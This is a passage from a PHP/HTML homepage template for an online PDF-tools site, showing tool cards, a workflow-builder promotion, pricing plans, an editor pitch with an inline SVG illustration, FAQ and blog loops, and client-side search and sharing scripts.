          <div class="xtool-icon-bg" style="background: #FEF3C7; color: #D97706;">
            <i class="fas fa-file-pdf"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">XPS to PDF</h3>
          <p class="xtool-card-desc">Convert XPS documents to PDF</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 29: Excel to JPG -->
      <a href="/tools/excel-to-jpg-converter" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #F0FDF4; color: #16A34A;">
            <i class="fas fa-file-image"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Excel to JPG</h3>
          <p class="xtool-card-desc">Convert sheets to JPG images</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 30: Excel to PNG -->
      <a href="/tools/excel-to-png-converter" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #F3E8FF; color: #9333EA;">
            <i class="fas fa-file-excel"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Excel to PNG</h3>
          <p class="xtool-card-desc">Export spreadsheets as PNG</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 30: Excel to PNG -->
      <a href="/tools/pdf-to-pdfa-converter" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #F3E8FF; color: #ff0000;">
            <i class="fas fa-file-pdf"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">PDF to PDF/A</h3>
          <p class="xtool-card-desc">Export pdf as PDF/A</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
    </div>
  </div>
</section>
<!-- ========== SECTION 3: PDF WORKFLOW BUILDER (REDESIGNED) ========== -->
<section class="toolinfo-section">
  <div class="toolinfo-container">
    <div class="info-grid">
      <div class="info-img-wrap">
        <div class="info-3d">
          <div class="info-card-back"></div>
          <div class="info-card-mid"></div>
          <div class="info-card-front">
            <div class="info-card-front-header">
              <i class="fas fa-diagram-project"></i>
              <span>PDF Workflow Builder — Visual Automation</span>
            </div>
            <div class="info-card-front-body">
              <div class="info-feature-row">
                <div class="ifr-icon"><i class="fas fa-link"></i></div>
                <span>Chain Tools: Merge → Compress → Style</span>
                <i class="fas fa-check" style="margin-left:auto;color:var(--info-red)"></i>
              </div>
              <div class="info-feature-row">
                <div class="ifr-icon"><i class="fas fa-clock"></i></div>
                <span>Batch Processing (up to 50 files)</span>
                <i class="fas fa-check" style="margin-left:auto;color:var(--info-red)"></i>
              </div>
              <div class="info-feature-row">
                <div class="ifr-icon"><i class="fas fa-chalkboard-user"></i></div>
                <span>Drag-drop visual workflow editor</span>
                <i class="fas fa-check" style="margin-left:auto;color:var(--info-red)"></i>
              </div>
              <div class="info-feature-row">
                <div class="ifr-icon"><i class="fas fa-infinity"></i></div>
                <span>Save & reuse custom workflows</span>
                <i class="fas fa-check" style="margin-left:auto;color:var(--info-red)"></i>
              </div>
              <div class="info-feature-row">
                <div class="ifr-icon"><i class="fas fa-cloud-upload-alt"></i></div>
                <span>Zero uploads / 100% local execution</span>
                <i class="fas fa-check" style="margin-left:auto;color:var(--info-red)"></i>
              </div>
              <div class="info-feature-row">
                <div class="ifr-icon"><i class="fas fa-share-alt"></i></div>
                <span>Export workflow as JSON / Share with team</span>
                <i class="fas fa-check" style="margin-left:auto;color:var(--info-red)"></i>
              </div>
            </div>
          </div>
        </div>
      </div>
      <div class="info-right">
        <div class="section-badge" style="display: inline-flex; align-items: center; gap: 8px; background: rgba(220,38,38,0.1); padding: 6px 14px; border-radius: 40px; color: var(--info-red); font-size: 0.8rem; font-weight: 600; margin-bottom: 20px;">
          <i class="fas fa-crown"></i> Build powerful automations
        </div>
        <h2>PDF Workflow Builder <span style="color: var(--info-red);">→ Visual. Smart. Free.</span></h2>
        <p class="info-desc">Design custom PDF processing pipelines without a single line of code. Connect actions like compress, merge, split, stamp, redact and style — then run them in one click. All processing stays on your device, always private.</p>
        <ul class="info-checklist">
          <li><div class="icl-icon"><i class="fas fa-mouse-pointer"></i></div><span><strong>Drag-and-drop interface</strong> — build workflows in seconds.</span></li>
          <li><div class="icl-icon"><i class="fas fa-layer-group"></i></div><span><strong>30+ ready-to-use actions</strong> — from metadata editing to overlay.</span></li>
          <li><div class="icl-icon"><i class="fas fa-code-branch"></i></div><span><strong>Conditional branches & loops</strong> — advanced automation.</span></li>
          <li><div class="icl-icon"><i class="fas fa-database"></i></div><span><strong>No server, no uploads</strong> — your documents never leave your browser.</span></li>
        </ul>
        <!-- Build workflow now button -->
        <a href="/public/tools/pdf-workflow.php" class="workflow-cta-btn">
          Build workflow now <i class="fas fa-arrow-right"></i>
        </a>
      </div>
    </div>
  </div>
</section>

     <!-- Popular Tools Section -->
<section class="popular-tools" id="popular">
    <div class="container">
        <!-- Badge Style Header -->
        <div class="section-badge-header" data-aos="fade-up">
            <div class="popular-badge-header">
                <i class="fas fa-fire"></i>
                <span>Most Popular Tools</span>
            </div>
            <p class="badge-description">Our community's most loved and frequently used PDF tools</p>
        </div>
        
        <div class="popular-tools-grid" id="popularToolsGrid">
            <?php foreach ($popular_tools as $index => $tool): 
                $badge_class = '';
                $badge_text = '';
                switch($tool['access_level']) {
                    case 'free':
                        $badge_class = 'badge-free';
                        $badge_text = 'Free';
                        break;
                    case 'starter':
                        $badge_class = 'badge-starter';
                        $badge_text = 'Starter';
                        break;
                    case 'pro':
                        $badge_class = 'badge-pro';
                        $badge_text = 'Pro';
                        break;
                }
            ?>
            <div class="popular-card" data-aos="fade-up" data-aos-delay="<?php echo $index * 50; ?>" onclick="location.href='/tools/<?php echo $tool['slug']; ?>';" style="cursor: pointer;">
                <!-- Fire Icon Badge -->
                <div class="popular-badge-corner">
                    <i class="fas fa-fire"></i>
                </div>
                
                <!-- Access Level Badge Top Right -->
                <div class="tool-badge-top">
                    <span class="badge <?php echo $badge_class; ?>"><?php echo $badge_text; ?></span>
                </div>
                
                <div class="popular-icon-wrapper">
                    <div class="popular-icon-bg" style="background: <?php echo $tool['icon_color']; ?>15;">
                        <i class="<?php echo $tool['icon']; ?>" style="color: <?php echo $tool['icon_color']; ?>;"></i>
                    </div>
                </div>
                
                <h3><?php echo $tool['name']; ?></h3>
                
                <!-- Two lines below title -->
                <div class="popular-title-line">
                    <div class="popular-line-1"></div>
                    <div class="popular-line-2"></div>
                </div>
                
                <p><?php echo substr($tool['description'], 0, 65); ?>...</p>
                
                <!-- Bottom Row -->
                <div class="popular-bottom-row">
                    <div class="popular-usage">
                        <i class="fas fa-chart-line"></i> <?php echo number_format($tool['usage_count']); ?> uses
                    </div>
                    <div class="popular-arrow">
                        <i class="fas fa-arrow-right"></i>
                    </div>
                </div>
            </div>
            <?php endforeach; ?>
        </div>
    </div>
</section>

    <!-- Pricing Section -->
    <section class="pricing-section">
        <div class="container">
            <div class="section-header" data-aos="fade-up">
                <h2>Simple, Transparent Pricing</h2>
                <p>Choose the plan that works best for you</p>
            </div>
            <div class="pricing-grid">
                <div class="pricing-card" data-aos="fade-up" data-aos-delay="0">
                    <div class="pricing-header">
                        <h3>Free</h3>
                        <div class="price">
                            <span class="currency">$</span>
                            <span class="amount">0</span>
                            <span class="period">/month</span>
                        </div>
                        <p>Perfect for occasional use</p>
                    </div>
                    <div class="pricing-features">
                        <ul>
                            <li><i class="fas fa-check"></i> Unlimited files per day</li>
                            <li><i class="fas fa-check"></i> Basic PDF tools</li>
                            <li><i class="fas fa-check"></i> Unlimited max file size</li>
                            <li><i class="fas fa-times"></i> Batch processing</li>
                            <li><i class="fas fa-times"></i> Priority support</li>
                        </ul>
                    </div>
                    <div class="pricing-footer">
                        <a href="/user/register.php" class="btn btn-outline" style="background: #fff; border: 2px solid #dc2626;padding:10px 20px;border-radius:40px">Get Started</a>
                    </div>
                </div>
            
                <div class="pricing-card featured" data-aos="fade-up" data-aos-delay="100">
                    <div class="popular-badge">Most Popular</div>
                    <div class="pricing-header">
                        <h3>Starter</h3>
                        <div class="price">
                            <span class="currency">$</span>
                            <span class="amount">3</span>
                            <span class="period">/month</span>
                        </div>
                        <p>For professionals</p>
                    </div>
                    <div class="pricing-features">
                        <ul>
                            <li><i class="fas fa-check"></i> Unlimited files per day</li>
                            <li><i class="fas fa-check"></i> 90% PDF tools</li>
                            <li><i class="fas fa-check"></i> Unlimited max file size</li>
                            <li><i class="fas fa-check"></i> Batch processing (5 files)</li>
                            <li><i class="fas fa-times"></i> Priority support</li>
                        </ul>
                    </div>
                    <div class="pricing-footer">
                        <a href="/user/register.php?plan=starter" class="btn btn-primary" style="background: #dc2626; border: 2px solid #fff;padding:10px 20px;border-radius:40px;">Choose Starter</a>
                    </div>
                </div>
                
                <div class="pricing-card" data-aos="fade-up" data-aos-delay="200">
                    <div class="pricing-header">
                        <h3>Pro</h3>
                        <div class="price">
                            <span class="currency">$</span>
                            <span class="amount">9</span>
                            <span class="period">/month</span>
                        </div>
                        <p>For businesses</p>
                    </div>
                    <div class="pricing-features">
                        <ul>
                            <li><i class="fas fa-check"></i> Unlimited files</li>
                            <li><i class="fas fa-check"></i> All PDF tools + Advanced</li>
                            <li><i class="fas fa-check"></i> Unlimited max file size</li>
                            <li><i class="fas fa-check"></i> Batch processing (20 files)</li>
                            <li><i class="fas fa-check"></i> Priority 24/7 support</li>
                        </ul>
                    </div>
                    <div class="pricing-footer">
                       <a href="/user/register.php?plan=pro" class="btn btn-outline" style="background: #fff; border: 2px solid #8b5cf6;padding:10px 20px;border-radius:40px;">Choose Pro</a>
                    </div>
                </div>
            </div>
        </div>
    </section>
    
   <section class="pdfx-editor-section">
  <div class="pdfx-container">
    <div class="pdfx-grid">
      <!-- Left side: Content -->
      <div class="pdfx-content">
        <div class="pdfx-badge">
          <i class="fas fa-crown"></i> Professional · Zero Uploads
        </div>
        <h2 class="pdfx-headline">Professional PDF Editor<br><span class="pdfx-highlight">Edit online. Fast. Secure.</span></h2>
        <p class="pdfx-description">Edit text, images, annotations, and forms directly in your browser. No file uploads — everything stays on your device. Enterprise-grade security with client-side processing.</p>
        
        <ul class="pdfx-features">
          <li><i class="fas fa-check-circle"></i> <strong>Edit text & fonts</strong> — change any text, size, or color</li>
          <li><i class="fas fa-check-circle"></i> <strong>Modify images</strong> — replace, resize, or remove images</li>
          <li><i class="fas fa-check-circle"></i> <strong>Annotate & comment</strong> — highlight, underline, sticky notes</li>
          <li><i class="fas fa-check-circle"></i> <strong>Fill & sign forms</strong> — complete PDF forms digitally</li>
          <li><i class="fas fa-check-circle"></i> <strong>100% private</strong> — no uploads, no servers, no tracking</li>
        </ul>
        
        <div class="pdfx-buttons">
          <a href="/public/tools/online-pdf-editor.php" class="pdfx-btn-primary">Edit PDF Now <i class="fas fa-arrow-right"></i></a>
          <a href="/public/tools/edit-pdf.php" class="pdfx-btn-secondary">Try Light Version <i class="fas fa-play"></i></a>
        </div>
        
        <div class="pdfx-trust">
          <i class="fas fa-shield-alt"></i> Used by 50,000+ professionals · GDPR compliant
        </div>
      </div>
      
      <!-- Right side: Larger SVG Image -->
      <div class="pdfx-svg-wrapper">
        <svg viewBox="0 0 500 420" xmlns="http://www.w3.org/2000/svg" style="width: 100%; height: auto; max-width: 600px;">
          <defs>
            <filter id="shadowLg" x="-5%" y="-5%" width="115%" height="115%">
              <feDropShadow dx="0" dy="10" stdDeviation="15" flood-color="#0f172a" flood-opacity="0.1"/>
            </filter>
            <linearGradient id="toolbarGrad" x1="0%" y1="0%" x2="100%" y2="0%">
              <stop offset="0%" style="stop-color:#1e293b"/>
              <stop offset="100%" style="stop-color:#0f172a"/>
            </linearGradient>
            <linearGradient id="accentGrad" x1="0%" y1="0%" x2="100%" y2="100%">
              <stop offset="0%" style="stop-color:#dc2626"/>
              <stop offset="100%" style="stop-color:#b91c1c"/>
            </linearGradient>
          </defs>
          
          <!-- Main document card -->
          <rect x="35" y="20" width="430" height="380" rx="28" fill="#ffffff" stroke="#e2e8f0" stroke-width="1.5" filter="url(#shadowLg)"/>
          
          <!-- Top toolbar area -->
          <rect x="35" y="20" width="430" height="56" rx="28" fill="url(#toolbarGrad)"/>
          <rect x="35" y="52" width="430" height="24" fill="url(#toolbarGrad)"/>
          
          <!-- Toolbar icons -->
          <circle cx="65" cy="48" r="10" fill="#ef4444"/>
          <circle cx="90" cy="48" r="10" fill="#f59e0b"/>
          <circle cx="115" cy="48" r="10" fill="#10b981"/>
          
          <!-- Tool buttons -->
          <rect x="145" y="40" width="40" height="16" rx="6" fill="#334155"/>
          <rect x="195" y="40" width="40" height="16" rx="6" fill="#334155"/>
          <rect x="245" y="40" width="40" height="16" rx="6" fill="#dc2626"/>
          
          <!-- Zoom indicator -->
          <rect x="410" y="40" width="40" height="16" rx="6" fill="#334155"/>
          
          <!-- Document editor area -->
          <rect x="65" y="95" width="370" height="280" rx="12" fill="#fefefe" stroke="#e2e8f0" stroke-width="1"/>
          
          <!-- Page indicator -->
          <rect x="230" y="80" width="40" height="12" rx="6" fill="#cbd5e1"/>
          
          <!-- Editable title -->
          <rect x="85" y="115" width="180" height="8" rx="4" fill="#0f172a" opacity="0.85"/>
          
          <!-- Subtitle -->
          <rect x="85" y="133" width="140" height="6" rx="3" fill="#94a3b8"/>
          
          <!-- Paragraph lines -->
          <rect x="85" y="155" width="320" height="5" rx="2.5" fill="#cbd5e1"/>
          <rect x="85" y="168" width="300" height="5" rx="2.5" fill="#cbd5e1"/>
          <rect x="85" y="181" width="330" height="5" rx="2.5" fill="#cbd5e1"/>
          <rect x="85" y="194" width="280" height="5" rx="2.5" fill="#cbd5e1"/>
          
          <!-- Editable image area -->
          <rect x="85" y="215" width="120" height="90" rx="8" fill="#f1f5f9" stroke="#cbd5e1" stroke-width="1.5" stroke-dasharray="6,4"/>
          <rect x="115" y="245" width="60" height="12" rx="4" fill="#94a3b8" opacity="0.6"/>
          <rect x="125" y="265" width="40" height="8" rx="3" fill="#cbd5e1"/>
          <!-- Image icon inside -->
          <polygon points="100,230 120,255 110,255 130,275 150,260 165,280 85,280" fill="#cbd5e1" opacity="0.5"/>
          
          <!-- Text beside image -->
          <rect x="220" y="220" width="130" height="6" rx="3" fill="#334155"/>
          <rect x="220" y="235" width="180" height="5" rx="2.5" fill="#cbd5e1"/>
          <rect x="220" y="248" width="160" height="5" rx="2.5" fill="#cbd5e1"/>
          <rect x="220" y="261" width="175" height="5" rx="2.5" fill="#cbd5e1"/>
          <rect x="220" y="274" width="120" height="5" rx="2.5" fill="#cbd5e1"/>
          
          <!-- Highlight annotation -->
          <rect x="85" y="295" width="200" height="18" rx="4" fill="#fef3c7" opacity="0.8"/>
          <rect x="85" y="295" width="80" height="18" rx="4" fill="#fbbf24" opacity="0.6"/>
          
          <!-- Comment bubble -->
          <rect x="385" y="285" width="32" height="22" rx="10" fill="#3b82f6"/>
          <circle cx="401" cy="296" r="4" fill="#ffffff"/>
          
          <!-- Text cursor blinking -->
          <rect x="165" y="113" width="2" height="12" rx="1" fill="#dc2626">
            <animate attributeName="opacity" values="1;0;1" dur="1s" repeatCount="indefinite"/>
          </rect>
          
          <!-- Floating mini toolbar -->
          <rect x="300" y="105" width="90" height="28" rx="14" fill="#1e293b"/>
          <circle cx="318" cy="119" r="6" fill="#ffffff" opacity="0.9"/>
          <circle cx="336" cy="119" r="6" fill="#ffffff" opacity="0.9"/>
          <circle cx="354" cy="119" r="6" fill="#ffffff" opacity="0.9"/>
          <rect x="366" y="113" width="2" height="12" rx="1" fill="#475569"/>
          <circle cx="378" cy="119" r="6" fill="#dc2626"/>
          
          <!-- Bottom status bar -->
          <rect x="65" y="360" width="370" height="15" rx="3" fill="#f8fafc"/>
          <rect x="80" y="363" width="60" height="9" rx="3" fill="#10b981"/>
          
          <!-- Secure badge at bottom right of card -->
          <rect x="380" y="358" width="50" height="14" rx="7" fill="#10b981"/>
          
          <!-- Floating security badge outside - making it prominent -->
          <rect x="330" y="390" width="120" height="28" rx="14" fill="#10b981" filter="url(#shadowLg)"/>
          <circle cx="348" cy="404" r="8" fill="#ffffff"/>
          <text x="355" y="408" font-size="10" fill="#ffffff" font-weight="bold">🔒 100% Local</text>
          
          <!-- Another badge: No Upload -->
          <rect x="35" y="390" width="130" height="28" rx="14" fill="#3b82f6" filter="url(#shadowLg)"/>
          <text x="55" y="408" font-size="10" fill="#ffffff" font-weight="bold">☁️ No Uploads</text>
          
          <!-- Lightning fast badge -->
          <rect x="180" y="390" width="120" height="28" rx="14" fill="#f59e0b" filter="url(#shadowLg)"/>
          <text x="200" y="408" font-size="10" fill="#ffffff" font-weight="bold">⚡ Lightning Fast</text>
        </svg>
      </div>
    </div>
  </div>
</section>

    <!-- FAQ Section -->
    <section class="faq-section">
        <div class="container">
            <div class="section-header" data-aos="fade-up">
                <h2>Frequently Asked Questions</h2>
                <p>Got questions? We've got answers</p>
            </div>
            <div class="faq-grid">
                <?php foreach ($faqs as $index => $faq): ?>
                <div class="faq-item" data-aos="fade-up" data-aos-delay="<?php echo $index * 50; ?>">
                    <div class="faq-question">
                        <h3><?php echo $faq['question']; ?></h3>
                        <i class="fas fa-chevron-down"></i>
                    </div>
                    <div class="faq-answer">
                        <p><?php echo $faq['answer']; ?></p>
                    </div>
                </div>
                <?php endforeach; ?>
            </div>
            
        </div>
    </section>
    
  <!-- Blog Section -->
<section class="blog-section">
    <div class="container">
        <div class="section-header" data-aos="fade-up">
            <h2>Latest from Our Blog</h2>
            <p>Tips, tutorials, and news about PDF management</p>
        </div>
        <div class="blog-grid">
            <?php 
            $blog_posts = getBlogPosts(3);
            foreach ($blog_posts as $index => $post): 
                // Fix image path for homepage
                $image_url = '';
                if ($post['featured_image'] && file_exists(dirname(__DIR__) . '/uploads/blog/' . $post['featured_image'])) {
                    $image_url = SITE_URL . 'uploads/blog/' . $post['featured_image'];
                }
            ?>
            <div class="blog-card" data-aos="fade-up" data-aos-delay="<?php echo $index * 100; ?>">
                <?php if ($image_url): ?>
                <div class="blog-image">
                    <img src="<?php echo $image_url; ?>" alt="<?php echo htmlspecialchars($post['featured_image_alt'] ?: $post['title']); ?>">
                </div>
                <?php else: ?>
                <div class="blog-image" style="background: linear-gradient(135deg, #667eea, #764ba2); display: flex; align-items: center; justify-content: center;">
                    <i class="fas fa-file-alt" style="font-size: 48px; color: white;"></i>
                </div>
                <?php endif; ?>
                <div class="blog-content">
                    <div class="blog-meta">
                        <span><i class="far fa-calendar"></i> <?php echo date('M d, Y', strtotime($post['created_at'])); ?></span>
                        <span><i class="far fa-clock"></i> <?php echo $post['read_time'] ?: 1; ?> min read</span>
                    </div>
                    <h3><?php echo htmlspecialchars($post['title']); ?></h3>
                    <p><?php echo htmlspecialchars($post['excerpt'] ?: substr(strip_tags($post['content']), 0, 100)); ?>...</p>
                    <a href="/blog/<?php echo $post['slug']; ?>" class="read-more">Read More <i class="fas fa-arrow-right"></i></a>
                </div>
            </div>
            <?php endforeach; ?>
        </div>
        <div class="blog-view-all" data-aos="fade-up">
            <a href="/blog.php" class="btn btn-outline" style="background: transparent; border: 2px solid #dc2626; padding: 12px 28px; border-radius: 40px;">View All Articles</a>
        </div>
    </div>
</section>
 


    
   <?php include 'includes/footer.php'; ?>
    <!-- Scripts -->
    <script src="https://unpkg.com/aos@2.3.1/dist/aos.js"></script>
    <script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>
    <script src="<?php echo ASSETS_URL; ?>js/main.js"></script>
    
    <script>
        // Initialize AOS
        AOS.init({
            duration: 1000,
            once: true,
            offset: 100
        });
        
        // Counter animation
        const counters = document.querySelectorAll('.counter');
        counters.forEach(counter => {
            const updateCount = () => {
                const target = parseInt(counter.getAttribute('data-count'));
                const count = parseInt(counter.innerText);
                const increment = target / 200;
                
                if (count < target) {
                    counter.innerText = Math.ceil(count + increment);
                    setTimeout(updateCount, 10);
                } else {
                    counter.innerText = target;
                }
            };
            updateCount();
        });
    </script>
    <script>
// Search functionality for tools
document.addEventListener('DOMContentLoaded', function() {
    const searchInput = document.getElementById('toolSearchInput');
    const clearBtn = document.getElementById('clearSearchBtn');
    const toolsGrid = document.getElementById('toolsGrid');
    const noResultsMsg = document.getElementById('noResultsMessage');
    const resultsCountSpan = document.getElementById('searchResultsCount');
    
    if (!searchInput) return;
    
    // Get all tool cards
    const toolCards = document.querySelectorAll('.tool-card');
    const totalTools = toolCards.length;
    
    // Function to perform search
    function performSearch() {
        const searchTerm = searchInput.value.toLowerCase().trim();
        let visibleCount = 0;
        
        if (searchTerm === '') {
            // Show all tools
            toolCards.forEach(card => {
                card.classList.remove('hidden-tool');
            });
            visibleCount = totalTools;
            clearBtn.style.display = 'none';
        } else {
            // Filter tools based on search term
            toolCards.forEach(card => {
                const toolName = card.getAttribute('data-tool-name') || card.querySelector('h3')?.innerText.toLowerCase() || '';
                const toolDesc = card.getAttribute('data-tool-description') || card.querySelector('p')?.innerText.toLowerCase() || '';
                
                if (toolName.includes(searchTerm) || toolDesc.includes(searchTerm)) {
                    card.classList.remove('hidden-tool');
                    visibleCount++;
                } else {
                    card.classList.add('hidden-tool');
                }
            });
            clearBtn.style.display = 'block';
        }
        
        // Update results count
        if (resultsCountSpan) {
            if (searchTerm === '') {
                resultsCountSpan.innerHTML = `Showing all ${totalTools} tools`;
            } else {
                resultsCountSpan.innerHTML = `Found ${visibleCount} tool${visibleCount !== 1 ? 's' : ''} matching "${searchTerm}"`;
            }
        }
        
        // Show/hide no results message
        if (noResultsMsg) {
            if (visibleCount === 0 && searchTerm !== '') {
                noResultsMsg.style.display = 'block';
                toolsGrid.style.display = 'none';
            } else {
                noResultsMsg.style.display = 'none';
                toolsGrid.style.display = 'grid';
            }
        }
    }
    
    // Debounce function for better performance
    let debounceTimer;
    function debouncedSearch() {
        clearTimeout(debounceTimer);
        debounceTimer = setTimeout(performSearch, 200);
    }
    
    // Event listeners
    searchInput.addEventListener('input', debouncedSearch);
    
    // Clear search button
    if (clearBtn) {
        clearBtn.addEventListener('click', function() {
            searchInput.value = '';
            performSearch();
            searchInput.focus();
        });
    }
    
    // Initialize - show all tools
    performSearch();
});
</script>
<script>
    // Social sharing functions (stop propagation to prevent card click)
function shareOnFacebook(toolName) {
    event.stopPropagation();
    window.open('https://www.facebook.com/sharer/sharer.php?u=' + encodeURIComponent(window.location.href), '_blank', 'width=600,height=400');
}

function shareOnTwitter(toolName) {
    event.stopPropagation();
    window.open('https://twitter.com/intent/tweet?text=' + encodeURIComponent('Check out ' + toolName + ' on PDF Tools Suite!') + '&url=' + encodeURIComponent(window.location.href), '_blank', 'width=600,height=400');
}

function shareOnPinterest(toolName) {
    event.stopPropagation();
    window.open('https://pinterest.com/pin/create/button/?url=' + encodeURIComponent(window.location.href) + '&description=' + encodeURIComponent(toolName), '_blank', 'width=600,height=400');
}

function shareOnInstagram(toolName) {
    event.stopPropagation();
    alert('Share this tool on Instagram: ' + window.location.href);
}
</script>
</body>
</html>